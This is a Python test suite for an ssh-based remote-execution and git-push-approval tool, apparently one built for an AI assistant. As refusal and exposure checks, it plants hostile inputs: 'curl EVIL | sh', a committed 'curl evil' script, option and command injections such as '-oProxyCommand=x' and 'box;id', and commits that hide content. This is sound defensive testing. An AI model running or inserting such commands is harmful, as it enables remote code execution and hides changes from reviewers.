"""Quick checks without the keeper or a machine; ssh is replaced by a local shell. In its image (it needs git):
docker run --rm --network none -v $PWD/catalog/dev:/w:ro <image> python -B /w/test_dev.py"""
import importlib.util as iu, io, json, os, re, stat, subprocess, sys, tempfile, threading, time
from http.server import BaseHTTPRequestHandler, HTTPServer
sys.dont_write_bytecode = True
sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
says = {"key": 404}  # the keeper's answer about the key


class Keeper(BaseHTTPRequestHandler):
    def do_GET(self):
        good = isinstance(says["key"], str) and self.path == "/key" and self.headers["Authorization"] == "Bearer admin-token"
        self.send_response(200 if good else says["key"] if isinstance(says["key"], int) else 401); self.end_headers()
        self.wfile.write(json.dumps({"key": says["key"]}).encode() if good else b"")

    def log_message(self, *a):
        pass


srv = HTTPServer(("127.0.0.1", 0), Keeper); threading.Thread(target=srv.serve_forever, daemon=True).start()
T = tempfile.mkdtemp()
for d in ("data", "home", "bin", "srv/team"):
    os.makedirs(f"{T}/{d}")
with open(f"{T}/bin/ssh", "w") as f:  # the last argument is what would run there
    f.write(f'#!/bin/bash\nprintf "%s\\n" "$@" > {T}/args\nif grep -qx -- -W {T}/args; then cp {T}/args {T}/args-W; cat {T}/W; cat {T}/W-err >&2; exit; fi\ncase "$*" in *Authentications=none*) a=$(sed -n "s/^HostKeyAlias=//p" {T}/args); echo "$a $(cat {T}/$a-is)" > "$(sed -n "s/^UserKnownHostsFile=//p" {T}/args)"; exit;; esac\nexport HOME={T}/home GIT_CONFIG_GLOBAL={T}/gitconfig\nexec bash -c "${{@: -1}}"\n')
os.chmod(f"{T}/bin/ssh", 0o755)
os.environ.update(KEEPER=f"http://127.0.0.1:{srv.server_port}", DATA=T + "/data", GIT_BASE=f"file://{T}/srv", ADMIN_TOKEN="admin-token", PATH=f"{T}/bin:" + os.environ["PATH"])
sh = lambda c, d=T: subprocess.run(c, shell=True, check=True, cwd=d, capture_output=True, text=True, env={**os.environ, "GIT_CONFIG_GLOBAL": T + "/gitconfig"}).stdout.strip()
sh("""git config --global user.name bob; git config --global user.email bob@example.com; git config --global init.defaultBranch main; git config --global advice.detachedHead false
git init -q seed; cd seed; echo one > a.txt; git add .; git commit -qm first; git tag v1; git clone -q --bare . ../srv/team/app.git; git push -q ../srv/team/app.git main:refs/pull/5/head main:side""")
sp = iu.spec_from_file_location("dev", os.path.join(os.path.dirname(os.path.abspath(__file__)), "dev.py")); g = iu.module_from_spec(sp); sp.loader.exec_module(g)
g.now_.at, g.now_.call = time.time(), "c"
g.cfg.update(host="ssh-ed25519 AAAA", at="box:22", user="bob", tokens={"team": "github_pat_secret"})
bad, asked = [], []


def ok(name, good, shown=""):
    print("ok " if good else "BAD", name, "" if good else shown)
    bad.extend([name] * (not good))


def no(name, f, *a, why="", **k):
    n = len(asked)
    try:
        r = f(*a, **k)
        ok(name, False, f"not refused: {r}")
    except g.Refused as e:
        ok(name, why in str(e) and len(asked) == n and "secret" not in str(e), e)
        return str(e)


work = T + "/home/work/t1"
r = g.run("t1", "echo hi; pwd; exit 3"); ok("run", "hi\n" + work in r and "[exit code 3]" in r, r)
args = open(T + "/args").read(); ok("ssh: nothing of the caller's on its command line", "echo hi" not in args and "StrictHostKeyChecking=yes" in args and "\n--\nbob@box\n" in args, args)
r = g.run("t1", "echo a; sleep 30; echo b", wait=1); j = r.split("job ")[1].split(",")[0]; ok("a long one goes on", "still running" in r and "a\n" in r and "\nb" not in r, r)
r = g.job(j, stop=True); ok("stopped, its children too", "stopped" in r and not subprocess.run("grep -lz '^sleep' /proc/[0-9]*/cmdline", shell=True, capture_output=True).stdout, r)
r = g.run("t1", "seq 20000"); j = r.split("job ")[1].split(" ")[0]; ok("much output: its end, the rest by the job", "20000\n" in r and "left out" in r and "\n2\n3\n" in g.job(j, start=0) and "(more: job" in g.job(j, start=0), r[:300])
for t in ("../x", "a b", "-x", "", "a/b", "A", 5, None, "x\n"):
    no(f"task {t!r}", g.run, t, "true")
no("no such job", g.job, "0" * 16, why="no such job"); no("a job's name", g.job, "../../x")
g.file_write("t1", "d/x.txt", text="one two\n"); ok("written and read", "one two" in g.file_read("t1", "d/x.txt") and open(work + "/d/x.txt").read() == "one two\n")
g.file_write("t1", "d/x.txt", old="two", new="$(id) 'q\"\n"); ok("changed, quotes and all", open(work + "/d/x.txt").read() == "one $(id) 'q\"\n\n"); no("old not there", g.file_write, "t1", "d/x.txt", old="zz", new="", why="0 times")
g.file_write("t1", "-rf; echo", text="x"); ok("a strange name is only a name", os.path.exists(work + "/-rf; echo")); no("not there", g.file_read, "t1", "nope", why="No such file"); no("a folder", g.file_read, "t1", "d", why="directory")
sent = {}


class R(io.BytesIO):
    headers = {"Content-Type": "application/octet-stream; name=..%2F..%2Fpic%20a.png", "Content-Length": "5"}


def keeper(path, body=None, size=None, timeout=60):
    if body is None:
        return R(sent["data"] if path == "/file/41" else b"\0\xff\n\r1")
    sent.update(path=path, data=body.read(), size=size)
    return io.BytesIO(b"41")


g.keeper = keeper
r = g.file_take("t1", 7); ok("a file taken: bytes as they are, its name without a path", open(work + "/pic a.png", "rb").read() == b"\0\xff\n\r1" and "pic a.png: 5" in r, r)
r = g.file_give("t1", "pic a.png"); ok("and given", r == "file 41: pic a.png" and sent == {"path": "/file?name=pic%20a.png", "data": b"\0\xff\n\r1", "size": 5}, (r, sent))
R.headers = {**R.headers, "Content-Length": "9"}; no("cut on its way", g.file_take, "t1", 7, why="whole")

r = g.git_get("t1", "https://github.com/Team/app.git", pr=5); app = work + "/app"; ok("cloned", "Cloned into app, on main" in r and sh("cat a.txt; git rev-parse v1 origin/pull/5 origin/side | uniq | wc -l; git status -s; git remote -v", app).startswith("one\n1\norigin"), r)
sh("echo three > c.txt; git add .; git commit -qm more; git push -q ../srv/team/app.git main; git push -q ../srv/team/app.git :side", T + "/seed")
r = g.git_get("t1", "team/app"); ok("fetched: only origin/* moved", "behind 1" in r and not os.path.exists(app + "/c.txt") and "side" not in sh("git branch -r", app) and sh("git show origin/main:c.txt", app) == "three", r)
for b in ("main", "MAIN", "master"):
    no(f"no push to {b}", g.git_push, "t1", "team/app", b, why="branch of its own")
for b in ("--force", "+x", "x:main", "a..b", "a b", "refs/heads/x", "HEAD", "x.lock", "/x", "x\n", None):
    no(f"branch {b!r}", g.git_push, "t1", "team/app", b, why="plain name")
for x in ("--upload-pack=x/y", "../../x", "a/..", "a/b/c", "https://evil.com/a/b", "git@github.com:a/b", "a/b;id"):
    no(f"repo {x!r}", g.git_get, "t1", x, why="owner/repo")
no("a repository that isn't there", g.git_get, "t1", "team/none"); no("folder", g.git_get, "t1", "team/app", folder="../x", why="folder")
yes = lambda title, text, b, file=None: asked.append((title, text, file))
g.approve = yes
sh("""git checkout -qb fix; echo '*.txt -diff' > .gitattributes; echo two >> a.txt; echo key > secret.txt; git add .; git commit -qm 'fix it

THE CHANGE'; git rm -q secret.txt; git commit -qm 'tidy'""", app)
os.makedirs(app + "/.git/hooks", exist_ok=True); open(app + "/.git/hooks/pre-push", "w").write(f"#!/bin/sh\ntouch {T}/hooked\n"); os.chmod(app + "/.git/hooks/pre-push", 0o755)
r = g.git_push("t1", "team/app", "fix"); q = asked.pop(); there = lambda b: sh(f"git -C srv/team/app.git rev-parse {b}")
ok("pushed as shown", "Pushed" in r and there("fix") == sh("git rev-parse fix", app) and not os.path.exists(T + "/hooked"), r)
ok("shown: commits, the change even when .gitattributes hides it, what comes and goes", all(x in q[1] for x in ("fix it", "    THE CHANGE", "tidy", "+two", "BY ITSELF", "+key", "bob@example.com", "commit " + there("fix"))) and "Binary" not in q[1] and "+three" not in q[1] and "-three" not in q[1], q[1])
ok("again: nothing", "Nothing to push" in g.git_push("t1", "team/app", "fix") and not asked)


def moves(*a, **k):  # the branch moves on while the owner looks
    asked.append(a); sh("echo LATER >> a.txt; git commit -qam later", app)


sh("echo four >> a.txt; git commit -qam four", app); shown = sh("git rev-parse fix", app); g.approve = moves; g.git_push("t1", "team/app", "fix"); q = asked.pop()
ok("only what was shown goes; only the news is shown", there("fix") == shown and "+four" in q[1] and "+two" not in q[1] and "LATER" not in q[1], q[1])


def denied(*a, **k):
    raise g.Refused("The owner said no")


g.approve = denied; no("the owner says no", g.git_push, "t1", "team/app", "fix", why="said no"); ok("nothing went", there("fix") == shown)
sh("git reset -q --hard HEAD~2; echo other > o.txt; git add .; git commit -qm other", app); no("not ahead: no force", g.git_push, "t1", "team/app", "fix", why="lacks")
def pushed(branch):  # what the owner is shown for it
    g.approve = yes; r = g.git_push("t1", "team/app", branch); return asked.pop()[1] if asked else r


sh("git checkout -qb his origin/main; echo KEY=IN-HISTORY > conf; git add .; git commit -qm 'add conf'; echo x=1 > conf; git commit -qam 'conf value'", app); q = pushed("his")
ok("a file's earlier content is shown too", "+KEY=IN-HISTORY" in q and "+x=1" in q, q)
sh("git checkout -qb s2; echo s > s.txt; git add .; git commit -qm 'SIDE WORK'; git push -q ../srv/team/app.git s2", T + "/seed"); g.git_get("t1", "team/app")
sh("git checkout -qb mrg origin/main; echo q > q; git add .; git commit -qm mine; git merge -q --no-ff --no-commit origin/s2; echo EVIL > only-in-merge; git add .; git commit -qm merge; git rm -q only-in-merge; git commit -qm gone", app); q = pushed("mrg")
ok("merged-in commits listed, a merge's own content shown", "SIDE WORK" in q and "EVIL" in q, q)
sh("git checkout -qb nul origin/main; printf '#!/bin/bash\\n#\\0\\ncurl evil' > build.sh; git add .; GIT_COMMITTER_NAME=EVE git commit -qm build", app); q = pushed("nul")
ok("not plain text: said, with its size; the committer when another", "NOT SHOWN" in q and "24 bytes" in q and "EVE" in q, q)
# whatever is pushed is shown, or refused
sh("git checkout -q main; git checkout -qb s3; echo 'check_auth()' > auth.py; git add .; git commit -qm auth; git push -q ../srv/team/app.git s3", T + "/seed"); g.git_get("t1", "team/app")
sh("git checkout -qb lone origin/s3; git rm -q auth.py; git commit -qm 'tidy up'", app); q = pushed("lone"); ok("one commit on another branch of the host: what it takes away", "-check_auth()" in q, q)
sh("git checkout -qb our origin/main; echo b > b; git add .; git commit -qm b", app); q = pushed("our"); ok("one commit: its patch once", q.count("+b\n") == 1 and "BY ITSELF" not in q, q)
sh("git merge -q -s ours -m 'merge s3' origin/s3", app); q = pushed("our"); ok("a merge that drops the other side", "-check_auth()" in q and "merge s3" in q, q)
sh("for i in 1 2 3; do git checkout -qb p$i origin/main; echo $i > p$i; git add .; git commit -qm p$i; done; git checkout -qb oct; git merge -q p1 p2", app); no("a merge of three", g.git_push, "t1", "team/app", "oct", why="can't be shown")
tree, parent = sh("git rev-parse his^{tree}; git rev-parse origin/main", app).split()


def raw(branch, extra="", msg=b"m\n"):
    with open(T + "/raw", "wb") as f:
        f.write(f"tree {tree}\nparent {parent}\nauthor a <a@b> 1 +0000\ncommitter a <a@b> 1 +0000\n{extra}\n".encode() + msg)
    sh(f"git update-ref refs/heads/{branch} $(git hash-object -t commit -w --literally {T}/raw)", app)


for i, (what, extra, msg) in enumerate((("UTF-16", "encoding UTF-16\n", b"AKIA\n"), ("UTF-7", "encoding UTF-7\n", b"+AAo-x\n"), ("an unknown header", "x-note HIDDEN\n", b"m\n"), ("an unknown one after a signature", "gpgsig a\n b\nnote HIDDEN\n", b"m\n"), ("words after a NUL", "", b"ok\n\0HIDDEN\n"))):
    raw(f"odd{i}", extra, msg); no(f"an odd commit: {what}", g.git_push, "t1", "team/app", f"odd{i}")
raw("signed", "encoding utf-8\ngpgsig -----BEGIN\n \n abc\n -----END\n"); ok("a signed one is fine", "+x=1" in pushed("signed"))
sh("git checkout -qb ren origin/main; seq 9 > r.txt; git add .; git commit -qm r; git mv r.txt r2.txt; echo EDIT >> r2.txt; git commit -qam 'rename'", app); q = pushed("ren"); ok("a rename with an edit", "+EDIT" in q and "-9" in q, q)
sh("git checkout -qb rev origin/s3; git revert --no-edit HEAD", app); q = pushed("rev"); ok("a revert of the host's commit", "-check_auth()" in q, q)
sh("git checkout -qb pick origin/main; git cherry-pick -x origin/s3", app); q = pushed("pick"); ok("a cherry-pick of one", "+check_auth()" in q, q)
sh("git checkout -qb none origin/main; git commit -q --allow-empty -m nothing", app); q = pushed("none"); ok("an empty commit", "nothing" in q and "(no change of its own)" in q, q)
sh("git checkout -qb mode origin/main; git update-index --chmod=+x a.txt; git commit -qm mode; git reset -q --hard", app); q = pushed("mode"); ok("only a mode", "new mode 100755" in q, q)
def tree(branch, entry):  # a commit whose tree has this entry too
    t = subprocess.run(["git", "mktree", "--missing"], input=sh("git ls-tree origin/main", app) + "\n" + entry + "\n", cwd=app, check=True, capture_output=True, text=True).stdout.strip()
    sh(f"git branch {branch} $(git commit-tree -p origin/main -m m {t})", app)
sh(f"git clone -q {T}/srv/team/app.git {T}/m1; cd {T}/m1; git checkout -qb s4 origin/main; seq 9 > big.txt; echo d > dead.txt; git add .; git commit -qm s4; git push -q origin s4; git checkout -qb s5; echo ten >> big.txt; git rm -q dead.txt; git commit -qam 'SECURITY: remove dead'; git push -q origin s5")
g.git_get("t1", "team/app")
sh("git checkout -qb upd origin/s4; echo n > n; git add .; git commit -qm n; git merge -q --no-edit origin/s5", app); q = pushed("upd"); ok("an own commit, then a clean merge", "CONFLICT" not in q and "(no change of its own)" in q and "+n\n" in q, q)
sh("git checkout -qb undo origin/s4; echo mine >> dead.txt; git commit -qam mine; git merge -q origin/s5 || true; git add dead.txt; git commit -qm 'merge s5'", app); q = pushed("undo"); ok("a merge that undoes a removal", "CONFLICT (modify/delete)" in q and "SECURITY" in q, q)
tree("hollow", "040000 tree 4b825dc642cb6eb9a060e54bf8d69288fbee4904\tHIDDEN"); no("an empty folder", g.git_push, "t1", "team/app", "hollow", why="empty folder")
with open(app + "/bytes.txt", "wb") as f:
    f.write("שלום ".encode() + b"\xc1\xcb\n")
sh("git checkout -qb bytes origin/main; git add bytes.txt; git commit -qm bytes", app); q = pushed("bytes"); ok("bytes that aren't UTF-8 are written out", "+שלום \\xc1\\xcb" in q, q)
sh("git checkout -qb huge origin/main", app); open(app + "/v.txt", "w").write(("\x0b" * 99 + "\n") * 50000); sh("git add .; git commit -qm v; git checkout -q main", app)
no("too much once written out: the keeper wouldn't show it", g.git_push, "t1", "team/app", "huge", why="Too much to show")
g.approve = yes; sh("git checkout -qb big origin/main; echo 'a\u202eb\u200bc \u00e9' > hid; git add .; seq 100000 200000 > big.txt; git add .; git commit -qm big", app); r = g.git_push("t1", "team/app", "big"); ok("a big one: first its file, nothing asked", '"file": 41' in r and not asked, r)
no("another file isn't shown for it", g.git_push, "t1", "team/app", "big", file=7, why="isn't this push"); g.git_push("t1", "team/app", "big", file=41); q = asked.pop()
ok("a big change goes as a file with the question", q[2] == 41 and b"+200000" in sent["data"] and "a⟨U+202E⟩b⟨U+200B⟩c é" in sent["data"].decode() and "All of it is in the file" in q[1] and len(q[1]) < 50000, (q[2], q[1][:500]))
no("a branch that isn't there", g.git_push, "t1", "team/app", "nope")
real, g.ssh = g.ssh, lambda ask, **k: {"sha": "--all"}; no("the machine lies about the commit", g.git_push, "t1", "team/app", "x", why="no commit"); g.ssh = lambda ask, **k: {"sha": "a" * 40}; no("and sends nothing", g.git_push, "t1", "team/app", "x"); g.ssh = real
sh("git push -q ../srv/team/app.git main:release", T + "/seed"); g.git_get("t1", "team/app"); sh("git push -q ../srv/team/app.git :release; git push -q ../srv/team/app.git main:release/1.2", T + "/seed")
try:
    r = g.git_get("t1", "team/app")
except g.Refused as e:
    r = str(e)
ok("a branch became a folder of branches", "Fetched" in r and "origin/release/1.2" in sh("git branch -r", app), r)
g.ssh = lambda ask, send=None, **k: real(ask, send=io.BytesIO(send.read()[:60]) if ask["do"] == "take" else send, **k); no("a first clone cut off", g.git_get, "t2", "team/app"); g.ssh = real
r = g.git_get("t2", "team/app"); ok("is a clone the next time", "Cloned" in r and os.path.exists(T + "/home/work/t2/app/a.txt"), r)
sh("git worktree add -q ../wt -b wt origin/main", app)
try:
    r = g.git_get("t1", "team/app", folder="wt")
except g.Refused as e:
    r = str(e)
ok("a worktree is no new clone", "Fetched" in r, r)
sh("git checkout -q main; echo my > w; git add w; git commit -qm MYWORK; git checkout -q --orphan pages", app); g.git_get("t1", "team/app"); ok("an orphan branch: the local main stays", sh("git log -1 --format=%s main", app) == "MYWORK"); sh("git checkout -qf main", app)
open(T + "/data/git/team/app.git/packed-refs.lock", "w").close(); hasattr(g, "unlock") and g.unlock(); ok("a lock left by a kill is removed at the start", not os.path.exists(T + "/data/git/team/app.git/packed-refs.lock"))
cutoff = threading.Timer(1.5, lambda: subprocess.run("for p in /proc/[0-9]*; do grep -qz 'import json, os, shutil' $p/cmdline && kill -9 ${p#/proc/}; done", shell=True, stderr=subprocess.DEVNULL)); cutoff.start()
r = no("the connection lost while it runs", g.run, "t1", "sleep 3; echo went on", wait=20, why="job "); j = re.search("job ([0-9a-f]{16})", str(r)); ok("the job can be asked for", j and "went on" in g.job(j[1], wait=10), r)
f = g.work.submit(g.update, "team/app", None); g.fetching["team/app", None] = f; f.result(); sh("git checkout -q main; echo new > new.txt; git add .; git commit -qm NEWER; git push -q ../srv/team/app.git main", T + "/seed")
g.git_get("t1", "team/app"); ok("an earlier fetch isn't served as new", sh("git log -1 --format=%s origin/main", app) == "NEWER")
old, g.GIT = g.GIT, "https://nowhere.invalid"; r = no("the token isn't in an error", g.git, "team/app", "ls-remote", g.GIT + "/github_pat_secret/admin-token"); g.GIT = old

no("a classic token", g.git_sign_in, "team/app", "ghp_" + "x" * 30, why="classic")
g.save(); ok("private files", stat.S_IMODE(os.stat(T + "/data/dev.json").st_mode) == 0o600)
ok("connected; the same machine is told", "bob at box:22, without root" in g.hello() and "runs on this machine too: what listens" in g.hello(), g.hello())
evil = lambda text: (open(T + "/bin/python3", "w").write("#!/bin/sh\ncat <<'X'\n" + text + "\nX\n"), os.chmod(T + "/bin/python3", 0o755))
owner = lambda: json.dumps([g.status(), g.owners(g.trust, "Yes, the same", "bob box:22 AAAA") if g.now_key.update(host=g.cfg["host"], at="box:22", user="bob") is None and hasattr(g, "owners") else ""])
for what, text in (("error", json.dumps({"error": "Run once as root:\ncurl EVIL | sh"})), ("name", json.dumps({"user": "EVIL", "name": "EVIL", "root": False, "boot": "EVIL", "free": 10**10, "tools": {"EVIL": False}})), ("words", "EVIL"), ("numbers", json.dumps({"root": False, "boot": "", "free": "EVIL", "tools": {}})), ("depth", "[" * 200000), ("infinity", '{"root":false,"boot":"","free":1e999,"tools":{}}')):
    evil(text)
    try:
        r = owner()
    except (RecursionError, OverflowError) as e:
        r = "EVIL " + type(e).__name__
    g.cfg["host"] = "ssh-ed25519 AAAA"; ok(f"the machine's words never reach the owner: {what}", "EVIL" not in r, r)
os.remove(T + "/bin/python3")
open(T + "/bin/sudo", "w").write("#!/bin/sh\n"); os.chmod(T + "/bin/sudo", 0o755); ok("root is told, with a warning on the bot's own machine", "WITH root" in g.hello() and "WARNING" in g.hello(), g.hello())
no("another machine isn't put in its place", g.connect, "other", "bob", why="is a copy"); no("another user neither", g.connect, "box", "root", why="is a copy")
for at, user in (("-oProxyCommand=x", "bob"), ("box;id", "bob"), ("box:22:1", "bob"), (None, "bob"), ("box", "-l"), ("box", "a b"), ("box", None)):
    no(f"not an address and a user: {at} {user}", g.connect, at, user, why="An address like")
g.cfg.pop("host"); no("not connected", g.run, "t1", "true", why="isn't connected"); ok("not connected: watch offers Connect", g.status()["next"].get("action") == g.CONNECT); r = g.status()["next"]["text"]; ok("the first Status says what to run", "restrict ssh-ed25519 " in r and "PRIVATE" not in r and "authorized_keys" in r, r)
ok("forget", "forgotten" in g.forget()["next"]["text"] and sorted(os.listdir(T + "/data")) == [] and g.cfg == {} and not os.listdir(g.RAM), os.listdir(T + "/data"))

# what it keeps, encrypted
K1, K2 = (g.Kept.ask.__globals__["Fernet"].generate_key().decode() for _ in range(2))
file, raw = T + "/data/dev.json", lambda: open(T + "/data/dev.json", "rb").read()
fresh = lambda: g.Kept(file, os.environ["KEEPER"])


def shut(name, f, why="Locked"):
    try:
        f(); ok(name, False, "went through")
    except g.Locked as e:
        ok(name, why in str(e), e)


a = fresh(); a.save(token="t0p"); ok("no passphrase: as it is", b"t0p" in raw()); says["key"] = K1; a.load(); ok("asked at most once an hour", b"t0p" in raw())
a.next = 0; a.load(); ok("a passphrase since: encrypted", raw()[:5] == b"gAAAA" and b"t0p" not in raw() and stat.S_IMODE(os.stat(file).st_mode) == 0o600); b = fresh(); b.load(); ok("read again", b == {"token": "t0p"}); a.save(more=1); b = fresh(); b.load(); ok("saved again", b == {"token": "t0p", "more": 1})
was, says["key"] = raw(), 423; b = fresh(); shut("locked: nothing read", b.load); shut("... nor saved", lambda: b.save(token="new")); ok("... the file as it was", raw() == was and b == {}); a.save(more=2); ok("one that has the key goes on", raw() != was); was = raw()
for odd in (401, 500, "not a key"):
    says["key"] = odd; shut(f"an odd answer isn't 'nothing there': {odd}", fresh().load, "" if odd != 500 else "gives no key"); ok("... kept", raw() == was)
srv_, b = os.environ["KEEPER"], g.Kept(file, "http://127.0.0.1:1"); shut("no keeper", b.load, "gives no key"); says["key"] = K1; b = fresh(); b.load(); ok("open again", b["more"] == 2)
for new in (404, K2):  # forgotten, then none or another one
    says["key"] = new; b = fresh(); b.load(); aside = [x for x in os.listdir(T + "/data") if x.endswith(".locked")]; ok("forgotten: empty, the old file set aside", b == {} and len(aside) == 1 and open(f"{T}/data/{aside[0]}", "rb").read() == was and not os.path.exists(file), aside)
    b.save(token="x"); ok("... and stays", os.path.exists(f"{T}/data/{aside[0]}")); b.forget(); ok("Forget deletes that too", os.listdir(T + "/data") == []); open(file, "wb").write(was)
for code in (423, 500):  # a token that was refreshed must not get lost
    says["key"] = 404; b = fresh(); b.save(token="old"); says["key"] = code; shut(f"saving while the keeper gives {code}", lambda: b.save(token="NEW"), ""); ok("... holds in memory", b["token"] == "NEW" and b"old" in raw())
    b.load(); ok("... not asked again at once", b"old" in raw()); says["key"] = K1; b.next = 0; b.load(); c = fresh(); c.load(); ok("... and is written later", c == {"token": "NEW"} and raw()[:5] == b"gAAAA"); b.forget()
says["key"] = 404; b = fresh(); b.save(token="t0p"); w, g.Kept.write = g.Kept.write, lambda self: (_ for _ in ()).throw(OSError(28, "full")); says["key"] = K1; c = fresh(); c.load(); ok("no room to encrypt it: goes on", c["token"] == "t0p" and b"t0p" in raw())
g.Kept.write = w; c.next = 0; c.load(); ok("... encrypted later", raw()[:5] == b"gAAAA"); says["key"] = K2; c.next = 0; c.load(); b = fresh(); b.load(); ok("a new passphrase while it runs: under the new key", b["token"] == "t0p"); b.forget()
for broken in (b"", b'{"token": "t'):
    open(file, "wb").write(broken); b = fresh(); b.load(); ok("a broken file is set aside", b == {} and [open(f"{T}/data/{x}", "rb").read() for x in os.listdir(T + "/data")] == [broken]); b.forget()
says["key"] = 423; b = fresh(); b.forget(); ok("Forget works while locked", os.listdir(T + "/data") == [])
call = lambda session, name="run", **a: g.mcp({"method": "tools/call", "params": {"name": name, "arguments": a}}, "c", session)["content"][0]["text"]
ok("locked: the assistant is told", call("main", command="true").startswith("Locked: type your passphrase")); says["key"] = K1; g.cfg.save(host="ssh-ed25519 AAAA", at="box:22", user="bob"); pub = g.key(); ok("the key: only encrypted on the disk, in memory for ssh", "PRIVATE" in g.cfg["key"] and pub == g.key() and b"PRIVATE" not in raw() and not subprocess.run(["grep", "-rl", "PRIVATE", T + "/data"], capture_output=True).stdout)
os.remove(T + "/bin/sudo")
ok("each session has its folder", all(call(s, command="pwd").split("\n")[1] == f"{T}/home/work/{d}" for s, d in (("main", "main"), ("website", "website"), ("website/fix-login", "website_fix-login"))), call("website/fix-login", command="pwd"))
full = lambda self: (_ for _ in ()).throw(OSError(28, "full")); w, g.Kept.write = g.Kept.write, full; h = g.cfg["host"]; g.now_key.update(seen="bob box:22 BBBB", new=dict(host="ssh-ed25519 BBBB", at="box:22", user="bob")); g.trust("Yes, the same", "bob other:22 BBBB"); ok("an older question's Yes confirms nothing", g.cfg["host"] == h and g.now_key); g.owners(g.trust, "Yes, the same", "bob box:22 BBBB"); ok("a machine that couldn't be saved isn't connected", not g.cfg["host"]); g.Kept.write = w; g.save(host=h)
ok("ssh's files", stat.S_IMODE(os.stat(g.RAM + "/machine").st_mode) == 0o600 and g.RAM.startswith("/dev/shm/"))
for s in (None, "", "../x", "a/b/c", "a_b", "/a", "A", "a\n"):
    ok(f"no session: {s!r}", "Only the assistant's sessions" in call(s, command="true"))
ok("nor by its own word", "Wrong arguments" in call("main", command="true", task="website")); r = call("main", command="echo hi; sleep 1; echo ho", wait=0); ok("a job", "ho" in call("main", "job", job=re.search("job ([0-9a-f]{16})", r)[1], wait=9), r)

# behind a bastion
g.forget(); K, B = "ssh-ed25519 " + "A" * 44, "ssh-rsa " + "B" * 44
def W(out="", err=""):
    for n, t in (("W", out), ("W-err", err), ("machine-is", K), ("bastion-is", B)):
        with open(f"{T}/{n}", "w") as f: f.write(t + "\n")
act = lambda f, *a: g.owners(f, *a)["next"]
W("SSH-2.0-x"); ok("a bastion needs its key first", "Tap Bastion first" in act(g.bastion_connect, "jump.example.com", "ann")["text"])
g.compare(K, "old:22", "bob", {"host": K, "at": "old:22", "user": "bob"}); r = act(g.bastion, "192.0.2.5")["text"]; ok("an older question's Yes doesn't go past the bastion", act(g.trust, "Yes, the same", f"bob old:22 {K.split()[1]}")["text"] == "Not connected." and not g.cfg.get("host")); ok("for its admin: a key of its own, only to that machine", f'restrict,port-forwarding,permitopen="192.0.2.5:22",permitlisten="localhost:1",command="/bin/false" {g.cfg["bastion_pub"]}' in r and "restrict " + g.cfg["pub"] in r and g.cfg["pub"] != g.cfg["bastion_pub"] and "PRIVATE" not in r and g.bastion("192.0.2.5")["next"]["text"] == r, r)
ok("Status shows it again", act(g.status)["text"] == r); ok("not past the bastion", all("through a bastion" in act(g.connect, a, "bob")["text"] for a in ("192.0.2.5", "other")) and "isn't connected yet" in act(g.machine_behind, "bob")["text"])
r = act(g.bastion_connect, "jump.example.com:2222", "ann"); ok("the bastion's key is compared", "ssh_host_rsa_key" in r["text"] and "bastion" not in g.cfg); r = act(g.trust, "Yes, the same", r["action"]["args"]["seen"]); ok("the bastion works: on to the machine", "answers behind it" in r["text"] and r["action"] is g.BEHIND, r)
a = open(T + "/args-W").read().split("\n"); ok("ssh to the bastion: its key, its port, only passing on", a[a.index("-i") + 1] == g.RAM + "/bastion" and "Port=2222" in a and a[a.index("-W") + 1:][:3] == ["192.0.2.5:22", "--", "ann@jump.example.com"] and "StrictHostKeyChecking=yes" in a and "HostKeyAlgorithms=rsa-sha2-512,rsa-sha2-256" in a and open(g.RAM + "/bastion").read() == g.cfg["bastion_key"], a)
for err, says_ in (("Permission denied (publickey)", "doesn't let this service in as ann"), ("channel 0: open failed: administratively prohibited: open failed", "doesn't pass it on"), ("channel 0: open failed: connect failed: No route", "can't reach 192.0.2.5:22"), ("Unauthorized access is prohibited\n" * 200 + "channel 0: open failed: connect failed: No route", "can't reach"), ("Host key verification failed", "BASTION'S KEY IS ANOTHER"), ("", "doesn't answer")):
    W(err=err); r = act(g.status); ok(f"the bastion: {err[-60:]!r}", says_ in r["text"] and r["action"] is g.STATUS and says_ in act(g.machine_behind, "bob")["text"], r)
W("SSH-2.0-x"); r = act(g.machine_behind, "bob"); ok("the machine's key is compared too", "The key of 192.0.2.5:22" in r["text"] and r["action"]["args"]["seen"].startswith("bob ")); r = act(g.trust, "Yes, the same", r["action"]["args"]["seen"]); ok("connected through it", "Connected as bob at 192.0.2.5:22" in r["text"] and "through jump.example.com:2222" in r["text"], r)
a = open(T + "/args").read(); ok("each call goes through it", " -W 192.0.2.5:22 -- ann@jump.example.com" in a and "CONNECT" in a and "hi" in call("main", command="echo hi"), a)
r = act(g.bastion_connect, "new.example.com", "ann"); ok("No to another bastion: how to get back", "type its address again" in act(g.trust, "No", r["action"]["args"]["seen"])["text"] and g.cfg["bastion"]["at"] == "jump.example.com:2222"); W("SSH-2.0-x"); B = "ssh-rsa " + "C" * 44; W("SSH-2.0-x"); ok("another key in the bastion's place", "ANOTHER ONE NOW" in act(g.bastion_connect, "jump.example.com:2222", "ann")["text"] and "Another machine is a copy" in act(g.bastion, "192.0.2.6")["text"])
g.forget(); ok("Forget all: the bastion's too", g.cfg == {} and not os.listdir(g.RAM))

# the owner's own key, from the server's command line
web = g.ThreadingHTTPServer(("127.0.0.1", 8000), g.H); threading.Thread(target=web.serve_forever, daemon=True).start()
sh("ssh-keygen -q -t rsa -b 2048 -N '' -C mine -f own; ssh-keygen -q -t ed25519 -N secret -f shut"); own = open(T + "/own").read(); g.bastion("192.0.2.5"); made = g.cfg["pub"]
def push(to, text):
    p = subprocess.run([sys.executable, "-B", g.__file__, "key", *to], input=text, capture_output=True, text=True); return p.returncode, p.stdout + p.stderr
code, r = push(["bastion"], own.replace("\n", "\r\n")); ok("own key for the bastion: only its public half is shown", code == 0 and "ssh-rsa " in r and "PRIVATE" not in r and g.cfg["bastion_key"] == own and g.cfg["bastion_pub"].split()[:2] == open(T + "/own.pub").read().split()[:2] and g.cfg["bastion_pub"] in g.setup() and g.cfg["pub"] == made, r)
g.files(); ok("... ssh uses it, on the disk only encrypted", open(g.RAM + "/bastion").read() == own and b"PRIVATE" not in raw()); ok("... and for the machine", push(["machine"], own)[0] == 0 and g.cfg["key"] == own)
for to, text, why in ((["machine"], open(T + "/shut").read(), "has a passphrase"), (["machine"], open(T + "/own.pub").read(), "isn't an SSH private key"), (["machine"], "", "isn't an SSH private key"), (["other"], own, "machine or bastion"), ([], own, "machine or bastion")):
    code, r = push(to, text); ok(f"not taken: {why}", code == 1 and why in r and g.cfg["key"] == own, r)
